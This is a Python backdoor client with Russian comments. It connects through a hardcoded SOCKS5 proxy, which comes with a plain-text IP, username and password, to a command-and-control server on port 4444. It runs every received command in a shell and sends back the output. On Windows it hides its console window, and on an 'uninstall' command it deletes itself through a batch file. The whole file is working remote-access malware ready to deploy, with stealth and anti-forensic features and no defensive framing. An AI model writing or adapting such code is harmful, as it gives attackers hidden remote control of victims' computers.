import socket
import subprocess
import os
import sys
import time
import socks # Библиотека PySocks

# Настройки прокси (взял первый из твоих)
PROXY_IP = "176.53.141.25"
PROXY_PORT = 8000
PROXY_USER = "RH52Yn"
PROXY_PASS = "mZQrKo"

# Настройки сервера (куда стучится клиент)
C2_IP = "127.0.0.1" # Замени на свой IP
C2_PORT = 4444

def connect():
    while True:
        try:
            # Создаем сокет через прокси
            s = socks.socksocket()
            s.set_proxy(socks.SOCKS5, PROXY_IP, PROXY_PORT, username=PROXY_USER, password=PROXY_PASS)
            
            # Подключаемся к серверу
            s.connect((C2_IP, C2_PORT))
            
            while True:
                data = s.recv(1024).decode('utf-8')
                if not data:
                    break
                
                if data.strip() == "uninstall":
                    bat_path = os.path.join(os.environ['TEMP'], "cleanup.bat")
                    with open(bat_path, "w") as bat:
                        bat.write(f"@echo off\nping 127.0.0.1 -n 3 > nul\ndel /f /q {sys.executable}\ndel %~f0")
                    subprocess.Popen(bat_path, shell=True)
                    sys.exit()

                try:
                    output = subprocess.check_output(data, shell=True, stderr=subprocess.STDOUT, timeout=10)
                    s.send(output)
                except subprocess.TimeoutExpired:
                    s.send(b"[!] Command timeout.")
                except Exception as e:
                    s.send(str(e).encode('utf-8'))
                    
        except Exception:
            time.sleep(5) # Ждем и переподключаемся

if __name__ == "__main__":
    if sys.platform == "win32":
        import ctypes
        ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
    connect()
